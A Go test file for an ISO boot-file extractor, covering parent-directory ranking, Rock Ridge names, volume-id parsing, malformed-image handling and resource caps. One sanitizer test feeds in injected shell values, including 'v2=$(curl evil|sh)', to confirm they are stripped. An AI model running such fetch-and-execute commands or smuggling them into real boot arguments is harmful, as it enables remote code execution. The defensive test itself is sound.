// iso_extract_test.go — EPIC 13 ISO-extraction edge-case tests:
// duplicate basenames ranked by parent dir, Rock Ridge long names on
// real genisoimage media, PVD volume-id padding, and ambiguous
// dirPrefix matching.
package main

import (
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/kdomanski/iso9660"
)

// helper: writeFilesISO fixture with {isoPath: content}.
func isoFixture(t *testing.T, volid string, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	mapped := map[string]string{}
	for inIso, body := range files {
		src := filepath.Join(dir, "src"+strings.ReplaceAll(inIso, "/", "_"))
		if err := os.WriteFile(src, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		mapped[inIso] = src
	}
	iso := filepath.Join(dir, "x.iso")
	if err := writeFilesISO(iso, volid, mapped); err != nil {
		t.Fatal(err)
	}
	return iso
}

// A basename living under BOTH the wanted dir and an unrelated dir
// must resolve to the wanted dir's copy — the gtk installer's
// initrd.gz must never shadow the text installer's. The decoy dir is
// named to sort FIRST so a naive first-match walk would pick wrong.
func TestExtractBootfilesParentRanking(t *testing.T) {
	iso := isoFixture(t, "DVD", map[string]string{
		"/aaa-decoy/vmlinuz": "WRONG",
		"/casper/vmlinuz":    "RIGHT",
		"/casper/initrd":     "initrd-data",
	})
	out := t.TempDir()
	got, err := extractBootfiles(iso, "casper", out,
		[]string{"vmlinuz", "initrd"})
	if err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(got["vmlinuz"])
	if string(b) != "RIGHT" {
		t.Fatalf("vmlinuz picked %q — parent ranking failed", b)
	}
}

// A non-empty dirPrefix is a requirement, not merely a preference:
// Fedora-family live media (nobara) keep the boot pair under
// /images/pxeboot — they must NOT satisfy debianlive's {"live",...}
// set, else the boot gets live-boot args instead of dracut's
// root=live:CDLABEL= and drops to an emergency shell.
func TestExtractBootfilesPrefixRequired(t *testing.T) {
	iso := isoFixture(t, "NOBARA", map[string]string{
		"/images/pxeboot/vmlinuz":    "K",
		"/images/pxeboot/initrd.img": "I",
		"/LiveOS/squashfs.img":       "S",
	})
	out := t.TempDir()
	if _, err := extractBootfiles(iso, "live", out,
		[]string{"vmlinuz", "initrd.img"}); err == nil {
		t.Fatal("pxeboot pair must not satisfy dirPrefix=live")
	}
	// The empty prefix still finds the same pair anywhere.
	got, err := extractBootfiles(iso, "", t.TempDir(),
		[]string{"vmlinuz", "initrd.img"})
	if err != nil {
		t.Fatalf("empty prefix should find the pair anywhere: %v", err)
	}
	if got["vmlinuz"] == "" || got["initrd.img"] == "" {
		t.Fatalf("empty-prefix extraction incomplete: %v", got)
	}
}

// Same basename under TWO dirs that both match the prefix: the
// winner is deterministic (last in ISO walk order wins among
// in-match candidates) — pin it so a refactor can't silently flip
// which layout an ambiguous ISO resolves to.
func TestExtractBootfilesAmbiguousPrefix(t *testing.T) {
	// ".install" sorts before "install.amd" in the ISO; both
	// normalise-match prefix "install".
	iso := isoFixture(t, "DVD", map[string]string{
		"/.install/vmlinuz":    "dot-install",
		"/install.amd/vmlinuz": "install-amd",
	})
	out := t.TempDir()
	got, err := extractBootfiles(iso, "install", out, []string{"vmlinuz"})
	if err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(got["vmlinuz"])
	// Last-walked in-match candidate wins → install.amd (sorted after
	// .install). If this flips, the ambiguity resolution changed.
	if string(b) != "install-amd" {
		t.Fatalf("ambiguous prefix resolved to %q", b)
	}
}

// Rock Ridge names: real distro ISOs carry stems >8 chars that plain
// ISO9660 mangles ("vmlinuz-6.12-x86_64" → VMLINUZ_6.;1). genisoimage
// -R preserves them via NM entries — extractBootfiles must see the
// RR name. Without -R the same want must FAIL, proving the RR path
// is what makes long names resolvable.
func TestExtractBootfilesRockRidge(t *testing.T) {
	geniso, err := exec.LookPath("genisoimage")
	if err != nil {
		t.Skip("genisoimage not installed — Rock Ridge fixture unavailable")
	}
	dir := t.TempDir()
	src := filepath.Join(dir, "root")
	if err := os.MkdirAll(filepath.Join(src, "boot"), 0o755); err != nil {
		t.Fatal(err)
	}
	long := "vmlinuz-6.12-x86_64"
	for name, body := range map[string]string{
		long:                  "kbytes",
		"initrd.img-6.12.img": "ibytes",
	} {
		if err := os.WriteFile(filepath.Join(src, "boot", name),
			[]byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	mk := func(rr bool) string {
		iso := filepath.Join(dir, map[bool]string{true: "rr.iso", false: "norr.iso"}[rr])
		args := []string{"-o", iso, "-V", "RRTEST", "-quiet"}
		if rr {
			args = append(args, "-R")
		}
		args = append(args, src)
		if out, err := exec.Command(geniso, args...).CombinedOutput(); err != nil {
			t.Fatalf("genisoimage rr=%v: %v\n%s", rr, err, out)
		}
		return iso
	}

	// With Rock Ridge the long names resolve.
	got, err := extractBootfiles(mk(true), "boot", dir,
		[]string{long, "initrd.img-6.12.img"})
	if err != nil {
		t.Fatalf("RR extraction: %v", err)
	}
	b, _ := os.ReadFile(got[long])
	if string(b) != "kbytes" {
		t.Fatalf("%s content %q", long, b)
	}

	// Without RR the 9+-char stems are mangled beyond recognition —
	// this is exactly why real media ships RR and why our own
	// diskfs seed ISOs (IEEE_P1282) need xorriso to verify.
	if _, err := extractBootfiles(mk(false), "boot",
		t.TempDir(), []string{long}); err == nil {
		t.Fatal("non-RR ISO must not resolve the long RR name")
	}
}

// Flavoured archiso respins (omarchy t2, ultimate-edition zen,
// athenaos aegis) suffix the kernel/initrd pair — the exact wants
// can't spell them, but a dir holding exactly one vmlinuz*linux* and
// one initramfs*linux* file is an unambiguous pair.
func TestExtractLivePairFlavoured(t *testing.T) {
	iso := isoFixture(t, "ARCH", map[string]string{
		"/arch/boot/x86_64/vmlinuz-linux-zen":       "K",
		"/arch/boot/x86_64/initramfs-linux-zen.img": "I",
		"/arch/airootfs.sfs":                        "S",
	})
	got, err := extractLivePair(iso, t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	for canon, want := range map[string]string{
		"vmlinuz-linux": "K", "initramfs-linux.img": "I"} {
		b, err := os.ReadFile(got[canon])
		if err != nil || string(b) != want {
			t.Fatalf("%s → %q/%v", canon, b, err)
		}
	}
}

// CachyOS ships two complete flavours in one dir (-cachyos and
// -cachyos-lts) — pairs are matched by flavour and the smallest name
// wins, deterministically. Real KVM: prepare died on "vmlinuz not
// found under /" treating the dir as ambiguous.
func TestExtractLivePairMultiFlavour(t *testing.T) {
	iso := isoFixture(t, "ARCH", map[string]string{
		"/arch/boot/x86_64/vmlinuz-linux-cachyos":           "K",
		"/arch/boot/x86_64/initramfs-linux-cachyos.img":     "I",
		"/arch/boot/x86_64/vmlinuz-linux-cachyos-lts":       "KL",
		"/arch/boot/x86_64/initramfs-linux-cachyos-lts.img": "IL",
	})
	got, err := extractLivePair(iso, t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	for canon, want := range map[string]string{
		"vmlinuz-linux": "K", "initramfs-linux.img": "I"} {
		b, err := os.ReadFile(got[canon])
		if err != nil || string(b) != want {
			t.Fatalf("%s → %q/%v", canon, b, err)
		}
	}
}

// Stock arch media carries initramfs-linux-fallback.img next to the
// real pair — an initrd whose flavour has no kernel must not turn
// the dir ambiguous.
func TestExtractLivePairOrphanFallback(t *testing.T) {
	iso := isoFixture(t, "ARCH", map[string]string{
		"/arch/boot/x86_64/vmlinuz-linux":                "K",
		"/arch/boot/x86_64/initramfs-linux.img":          "I",
		"/arch/boot/x86_64/initramfs-linux-fallback.img": "F",
	})
	got, err := extractLivePair(iso, t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(got["initramfs-linux.img"]); string(b) != "I" {
		t.Fatalf("orphan fallback initrd must not shadow the real pair: %q", b)
	}
}

// Two dirs each holding a valid pair → the pick would be a guess;
// fail honestly so the OS stays on the visual path.
func TestExtractLivePairAmbiguous(t *testing.T) {
	iso := isoFixture(t, "ARCH", map[string]string{
		"/a/boot/x86_64/vmlinuz-linux-zen":       "K1",
		"/a/boot/x86_64/initramfs-linux-zen.img": "I1",
		"/b/boot/x86_64/vmlinuz-linux-lts":       "K2",
		"/b/boot/x86_64/initramfs-linux-lts.img": "I2",
	})
	if _, err := extractLivePair(iso, t.TempDir()); err == nil {
		t.Fatal("two live pairs must fail, not guess")
	}
}

// A dir with a kernel but no matching initrd is not a pair.
func TestExtractLivePairIncomplete(t *testing.T) {
	iso := isoFixture(t, "ARCH", map[string]string{
		"/arch/boot/x86_64/vmlinuz-linux-zen": "K",
		"/arch/airootfs.sfs":                  "S",
	})
	if _, err := extractLivePair(iso, t.TempDir()); err == nil {
		t.Fatal("kernel without initrd must fail")
	}
}

// isoLiveBasedir reports the top-level dir holding airootfs.sfs —
// blackarch/sysresccd respins rename it and the cmdline needs
// archisobasedir=… to find the rootfs.
func TestISOLiveBasedir(t *testing.T) {
	iso := isoFixture(t, "ARCH", map[string]string{
		"/sysresccd/airootfs.sfs":              "S",
		"/sysresccd/boot/x86_64/vmlinuz":       "K",
		"/sysresccd/boot/x86_64/sysresccd.img": "I",
	})
	got, err := isoLiveBasedir(iso)
	if err != nil {
		t.Fatal(err)
	}
	if got != "sysresccd" {
		t.Fatalf("basedir %q, want sysresccd", got)
	}
	// No squashfs → empty, caller falls back to the arch default.
	iso2 := isoFixture(t, "X", map[string]string{"/a/b": "x"})
	got, err = isoLiveBasedir(iso2)
	if err != nil || got != "" {
		t.Fatalf("no-squashfs basedir %q/%v", got, err)
	}
}

// PVD volume id: space-padded to 32 bytes — interior spaces survive,
// trailing pad is trimmed, and the field never leaks past byte 72.
func TestIsoVolumeIDPadding(t *testing.T) {
	iso := isoFixture(t, "MY VOL", map[string]string{"/a": "x"})
	got, err := isoVolumeID(iso)
	if err != nil {
		t.Fatal(err)
	}
	if got != "MY VOL" {
		t.Fatalf("volume id %q — interior space must survive, pad trimmed", got)
	}
	// 32-char id fills the whole field with no NUL terminator.
	long := strings.Repeat("V", 32)
	iso2 := isoFixture(t, long, map[string]string{"/a": "x"})
	got, err = isoVolumeID(iso2)
	if err != nil {
		t.Fatal(err)
	}
	if got != long {
		t.Fatalf("32-char volume id %q", got)
	}
}

// dirNorm/dirMatch contract: ISO9660 can't hold '.' or '_' in base
// names reliably, so prefixes match on alnum-normalised forms —
// "install.amd", ".install" and "INSTALLAMD" are all the same dir.
// The match is substring-both-ways ON PURPOSE: nested prefixes like
// "install/gtk" rely on the leaf dir ("gtk") substring-matching the
// normalised prefix ("installgtk") — tightening to HasPrefix would
// demote gtk's files below /install/'s own copies.
func TestDirMatchNormalisation(t *testing.T) {
	for _, tc := range []struct{ disc, prefix string }{
		{"INSTALL_AMD", "install.amd"},
		{"installamd", "install.amd"},
		{".INSTALL", "install"},
		{"INSTALL", "install/gtk"}, // truncation both ways
		{"gtk", "install/gtk"},     // nested leaf — substring is load-bearing
		{"boot", "images/pxeboot"}, // loose but harmless: ranking + alts decide
	} {
		if !dirMatch(tc.disc, tc.prefix) {
			t.Fatalf("dirMatch(%q,%q) false", tc.disc, tc.prefix)
		}
	}
	for _, tc := range []struct{ disc, prefix string }{
		{"casper", "install.amd"},
		{"ubuntu", "boot"},
	} {
		if dirMatch(tc.disc, tc.prefix) {
			t.Fatalf("dirMatch(%q,%q) should be false", tc.disc, tc.prefix)
		}
	}
}

// malformedISO builds a minimal ISO9660 image whose root directory
// holds a truncated directory entry — length 10, below the 34-byte
// fixed header the vendored reader indexes unconditionally. This is
// the guix install-ISO failure mode: media we don't control must
// degrade to an ordinary read error, never a panic that kills the
// run (isoPanicGuard). Hand-built because genisoimage cannot emit
// corrupt records.
func malformedISO(t *testing.T) string {
	t.Helper()
	img := make([]byte, 22*2048)
	sector := func(n int) []byte { return img[n*2048 : (n+1)*2048] }
	de := func(dst []byte, id byte) {
		dst[0] = 34
		binary.LittleEndian.PutUint32(dst[2:6], 20)
		binary.BigEndian.PutUint32(dst[6:10], 20)
		binary.LittleEndian.PutUint32(dst[10:14], 2048)
		binary.BigEndian.PutUint32(dst[14:18], 2048)
		dst[25] = 2 // directory
		binary.LittleEndian.PutUint16(dst[28:30], 1)
		binary.BigEndian.PutUint16(dst[30:32], 1)
		dst[32] = 1 // identifier length
		dst[33] = id
	}

	// PVD at sector 16.
	pvd := sector(16)
	pvd[0] = 1
	copy(pvd[1:6], "CD001")
	pvd[6] = 1
	binary.LittleEndian.PutUint32(pvd[80:84], 22)
	binary.BigEndian.PutUint32(pvd[84:88], 22)
	binary.LittleEndian.PutUint16(pvd[120:122], 1)
	binary.BigEndian.PutUint16(pvd[122:124], 1)
	binary.LittleEndian.PutUint16(pvd[124:126], 1)
	binary.BigEndian.PutUint16(pvd[126:128], 1)
	binary.LittleEndian.PutUint16(pvd[128:130], 2048)
	binary.BigEndian.PutUint16(pvd[130:132], 2048)
	binary.LittleEndian.PutUint32(pvd[132:136], 10)
	binary.BigEndian.PutUint32(pvd[136:140], 10)
	de(pvd[156:190], 0)

	// Volume descriptor terminator at sector 17.
	term := sector(17)
	term[0] = 255
	copy(term[1:6], "CD001")
	term[6] = 1

	// Root directory at sector 20: "." and ".." then the malformed
	// entry — length 10 makes UnmarshalBinary slice past its data.
	dir := sector(20)
	de(dir[0:34], 0)
	de(dir[34:68], 1)
	dir[68] = 10

	iso := filepath.Join(t.TempDir(), "bad.iso")
	if err := os.WriteFile(iso, img, 0o600); err != nil {
		t.Fatal(err)
	}
	return iso
}

// Every iso9660 touchpoint must degrade a malformed image to an
// error — none may panic. extractBootfiles/listISODir/isoAppendArgs
// are the paths provider prepare() walks on every serial install.
func TestISO9660MalformedNoPanic(t *testing.T) {
	iso := malformedISO(t)
	if _, err := extractBootfiles(iso, "", t.TempDir(),
		[]string{"anyfile"}); err == nil {
		t.Fatal("malformed ISO must fail extraction, not succeed")
	}
	// listISODir degrades per-directory: the corrupt root yields an
	// empty listing — error or empty are both honest "nothing found".
	if names, err := listISODir(iso, ""); err == nil && len(names) != 0 {
		t.Fatalf("malformed ISO must not yield entries: %v", names)
	}
	if _, ok := isoAppendArgs(iso); ok {
		t.Fatal("malformed ISO must report no boot args")
	}
}

// sanitizeBootArgs is the gate between an ISO's own bootloader config
// and the conf's boot_args="..." line: kernel cmdlines never carry
// shell metacharacters, so any field with one is dropped — including
// mid-token $(...)/backticks the old prefix-only filter missed.
func TestSanitizeBootArgs(t *testing.T) {
	in := "root=live:CDLABEL=X console=ttyS0 quiet splash " +
		"x=$(id) y=`id` z=\"q\" w='s' v=a;b p=a|b q=a&b r=a<b s=a>b " +
		"t=a\\b u=${HOME} v2=$(curl evil|sh) ok=root=fstab"
	got := sanitizeBootArgs(in)
	for _, bad := range []string{"$(", "`", "\"", "'", ";", "|", "&", "<", ">", "\\", "${"} {
		if strings.Contains(got, bad) {
			t.Fatalf("sanitizeBootArgs kept %q in %q", bad, got)
		}
	}
	for _, want := range []string{"root=live:CDLABEL=X", "console=ttyS0", "quiet", "splash", "ok=root=fstab"} {
		if !strings.Contains(got, want) {
			t.Fatalf("sanitizeBootArgs dropped %q from %q", want, got)
		}
	}
	if sanitizeBootArgs("") != "" || sanitizeBootArgs("   ") != "" {
		t.Fatal("empty input must yield empty")
	}
}

// QP-ISO-005: isoVolumeID reads the PVD at sector 16 raw — corrupt
// descriptors, wrong type bytes, missing magic and empty/blank ids
// must all degrade to an error, never a bogus label that dracut's
// root=live:CDLABEL= would then fail to match.
func TestIsoVolumeIDEdges(t *testing.T) {
	mk := func(mut func(b []byte)) string {
		p := filepath.Join(t.TempDir(), "v.iso")
		img := make([]byte, 17*2048)
		pvd := img[16*2048:]
		pvd[0] = 1
		copy(pvd[1:6], "CD001")
		copy(pvd[40:72], "TESTLABEL")
		if mut != nil {
			mut(pvd)
		}
		if err := os.WriteFile(p, img, 0o600); err != nil {
			t.Fatal(err)
		}
		return p
	}
	if got, err := isoVolumeID(mk(nil)); err != nil || got != "TESTLABEL" {
		t.Fatalf("valid PVD: %q %v", got, err)
	}
	// Wrong descriptor type (0xFF terminator sits at sector 17+).
	if _, err := isoVolumeID(mk(func(b []byte) { b[0] = 0xFF })); err == nil {
		t.Fatal("type 0xFF must fail")
	}
	// Bad magic.
	if _, err := isoVolumeID(mk(func(b []byte) { copy(b[1:6], "XXXXX") })); err == nil {
		t.Fatal("bad magic must fail")
	}
	// Empty / blank volume id.
	if _, err := isoVolumeID(mk(func(b []byte) {
		for i := 40; i < 72; i++ {
			b[i] = ' '
		}
	})); err == nil {
		t.Fatal("blank volume id must fail")
	}
	// Truncated file — ReadAt past EOF errors.
	short := filepath.Join(t.TempDir(), "short.iso")
	if err := os.WriteFile(short, make([]byte, 100), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := isoVolumeID(short); err == nil {
		t.Fatal("truncated ISO must fail")
	}
	// Trailing-space-padded id still parses (real media pads with
	// spaces/NULs — only the trimmed form is the label).
	if got, err := isoVolumeID(mk(func(b []byte) {
		copy(b[40:72], "PADDED                ")
	})); err != nil || got != "PADDED" {
		t.Fatalf("padded id: %q %v", got, err)
	}
}

// TestKdomanskiReadsP1282Names is the ISO-R-001 regression: ISOs
// written by diskfs advertise Rock Ridge as IEEE_P1282 (RRIP 1.12).
// The vendored kdomanski fork accepts that ER identifier, so
// File.Name() must return the real Rock Ridge names — not the lossy
// ISO9660-mangled forms ("user-data" must not surface as "USER_DAT").
func TestKdomanskiReadsP1282Names(t *testing.T) {
	iso := isoFixture(t, "CIDATA", map[string]string{
		"/user-data":      "#cloud-config\n",
		"/meta-data":      "instance-id: x\n",
		"/nested/dir":     "x",
		"/casper/vmlinuz": "k",
		"/casper/initrd":  "i",
	})
	f, err := os.Open(iso)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	img, err := iso9660.OpenImage(f)
	if err != nil {
		t.Fatalf("OpenImage: %v", err)
	}
	var names []string
	var walk func(dir *iso9660.File) error
	walk = func(dir *iso9660.File) error {
		kids, err := dir.GetChildren()
		if err != nil {
			return err
		}
		for _, k := range kids {
			names = append(names, k.Name())
			if k.IsDir() {
				if err := walk(k); err != nil {
					return err
				}
			}
		}
		return nil
	}
	root, err := img.RootDir()
	if err != nil {
		t.Fatal(err)
	}
	if err := walk(root); err != nil {
		t.Fatal(err)
	}
	joined := strings.Join(names, "\n")
	for _, want := range []string{"user-data", "meta-data", "nested", "casper", "vmlinuz", "initrd"} {
		if !strings.Contains(joined, want) {
			t.Fatalf("RR name %q missing from kdomanski listing: %v", want, names)
		}
	}
	if strings.Contains(joined, "USER_DAT") || strings.Contains(joined, "META_DAT") {
		t.Fatalf("mangled ISO9660 names leaked through: %v", names)
	}
}

// ISO-R-004: every ISO tree walk is bounded — entries visited,
// recursion depth and extracted bytes. A hostile or corrupt image
// must fail fast with errISOLimit instead of exhausting host stack,
// memory or disk. The caps are package vars precisely so this test
// can shrink them against a small fixture.
func TestISOWalkResourceLimits(t *testing.T) {
	iso := isoFixture(t, "LIMITS", map[string]string{
		"/boot/vmlinuz": "k",
		"/boot/initrd":  "i",
		"/other/file":   "o",
	})
	// Save+restore the package-level caps.
	defer func() {
		isoMaxEntries, isoMaxDepth = 200_000, 64
		isoMaxFile, isoMaxTotal = int64(2<<30), int64(4<<30)
	}()

	// Entry cap: only the root dir visit is allowed → the walk hits
	// the cap descending into /boot.
	isoMaxEntries = 1
	if _, err := listISODir(iso, ""); !errors.Is(err, errISOLimit) {
		t.Fatalf("entry cap: got %v", err)
	}
	isoMaxEntries = 200_000

	// Depth cap: /boot and /other sit at depth 1 — cap 0 rejects them.
	isoMaxDepth = 0
	if _, err := extractBootfiles(iso, "boot", t.TempDir(),
		[]string{"vmlinuz"}); !errors.Is(err, errISOLimit) {
		t.Fatalf("depth cap: got %v", err)
	}
	isoMaxDepth = 64

	// Per-file cap: a 1-byte payload exceeds a 0-byte limit.
	isoMaxFile = 0
	if _, err := extractBootfiles(iso, "boot", t.TempDir(),
		[]string{"vmlinuz"}); !errors.Is(err, errISOLimit) {
		t.Fatalf("file cap: got %v", err)
	}
	isoMaxFile = int64(2 << 30)

	// Total cap: two tiny files exceed a 1-byte walk budget.
	isoMaxTotal = 1
	if _, err := extractBootfiles(iso, "", t.TempDir(),
		[]string{"vmlinuz", "initrd", "file"}); !errors.Is(err, errISOLimit) {
		t.Fatalf("total cap: got %v", err)
	}
}

// ISO-R-002: a real ISO nested as deep as the writer allows (diskfs
// caps ISO9660 dirs at ~8 levels) must trip a shrunken depth cap
// MID-WALK — proving the recursion passes an incrementing depth, not
// a constant. A hostile hand-crafted ISO can nest far deeper than
// diskfs ever writes, which is exactly what the default cap of 64
// guards; the reader itself has no depth limit of its own.
func TestISODepthBombMidWalk(t *testing.T) {
	// 8 nested dirs — the deepest diskfs will emit.
	deep := "/" + strings.Repeat("d/", 8) + "leaf"
	iso := isoFixture(t, "BOMB", map[string]string{deep: "x"})
	defer func() { isoMaxDepth = 64 }()
	isoMaxDepth = 4
	if _, err := listISODir(iso, ""); !errors.Is(err, errISOLimit) {
		t.Fatalf("8-deep ISO under cap 4 must trip mid-walk, got %v", err)
	}
	// Sanity: at the default cap the same ISO walks clean.
	isoMaxDepth = 64
	if _, err := listISODir(iso, ""); err != nil {
		t.Fatalf("8-deep ISO under default cap must pass: %v", err)
	}
}

// Multi-sector directory regression (ISO-R-002): the ISO reader used
// to let de.SystemUse alias the per-sector read buffer, so in any
// directory spanning >1 sector the records of earlier sectors decoded
// the NEXT sector's bytes as their SUSP data. On real media (SNGDEB
// FreePBX) that turned install.amd's PX into a file-mode entry and
// IsDir()=false hid the whole subtree. This fixture forces the root
// directory past one 2048-byte sector with Rock Ridge records and
// requires the install.amd subtree to stay traversable.
func TestExtractBootfilesMultiSectorDir(t *testing.T) {
	geniso, err := exec.LookPath("genisoimage")
	if err != nil {
		t.Skip("genisoimage not installed — RR fixture unavailable")
	}
	dir := t.TempDir()
	src := filepath.Join(dir, "root")
	// The subdir must sort BEFORE the filler entries: genisoimage
	// writes directory records in name order, and only records in
	// non-final sectors get their SUSP data clobbered by the next
	// sector read — a dir sorting last would dodge the bug.
	amd := filepath.Join(src, "aaa-boot")
	if err := os.MkdirAll(amd, 0o755); err != nil {
		t.Fatal(err)
	}
	for name, body := range map[string]string{
		"vmlinuz":     "kbytes",
		"initrd.gz":   "ibytes",
		"gtk/vmlinuz": "gkbytes",
	} {
		p := filepath.Join(amd, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	// ~45 RR-named root entries push the root directory record past
	// one sector; every record carries NM+PX+TF SUSP payloads.
	for i := 0; i < 45; i++ {
		name := fmt.Sprintf("filler-package-with-long-name-%02d", i)
		if err := os.WriteFile(filepath.Join(src, name+".deb"),
			[]byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	iso := filepath.Join(dir, "multi.iso")
	out, err := exec.Command(geniso, "-o", iso, "-V", "MULTISEC",
		"-R", "-quiet", src).CombinedOutput()
	if err != nil {
		t.Fatalf("genisoimage: %v\n%s", err, out)
	}
	got, err := extractBootfiles(iso, "aaa-boot", t.TempDir(),
		[]string{"vmlinuz", "initrd.gz"})
	if err != nil {
		t.Fatalf("multi-sector dir extraction: %v", err)
	}
	b, err := os.ReadFile(got["vmlinuz"])
	if err != nil || string(b) != "kbytes" {
		t.Fatalf("vmlinuz content %q err=%v", b, err)
	}
	// The clobbered-SU bug also corrupts NM names of records in
	// non-final sectors — every filler must still read back under
	// its Rock Ridge name, not an ISO9660-mangled or garbage one.
	listed, err := listISODir(iso, "")
	if err != nil {
		t.Fatalf("listISODir: %v", err)
	}
	seen := map[string]bool{}
	for _, n := range listed {
		seen[n] = true
	}
	for i := 0; i < 45; i++ {
		want := fmt.Sprintf("filler-package-with-long-name-%02d.deb", i)
		if !seen[want] {
			t.Fatalf("RR name %q lost to SUSP clobbering (have %d names)", want, len(listed))
		}
	}
}

// MoLinux 6.0 (Zoraida) ships the casper pair as casper/vmlinuz +
// casper/initrd.gz — gzip-compressed initramfs, a spelling none of
// the other casper sets carry. Verified against the real ISO's Rock
// Ridge names (probe 2026-12-02).
func TestExtractCandidatesCasperInitrdGz(t *testing.T) {
	iso := isoFixture(t, "MOLINUX", map[string]string{
		"/casper/vmlinuz":             "KERNEL",
		"/casper/initrd.gz":           "INITRD",
		"/casper/filesystem.squashfs": "SQUASH",
	})
	got, err := extractCandidates(iso, t.TempDir(), [][]string{
		{"casper", "vmlinuz", "initrd"},
		{"casper", "vmlinuz", "initrd.img"},
		{"casper", "vmlinuz", "initrd.lz"},
		{"casper", "vmlinuz", "initrd.gz"},
	})
	if err != nil {
		t.Fatalf("casper initrd.gz set must match: %v", err)
	}
	b, _ := os.ReadFile(got["initrd.gz"])
	if string(b) != "INITRD" {
		t.Fatalf("initrd.gz content %q", b)
	}
}
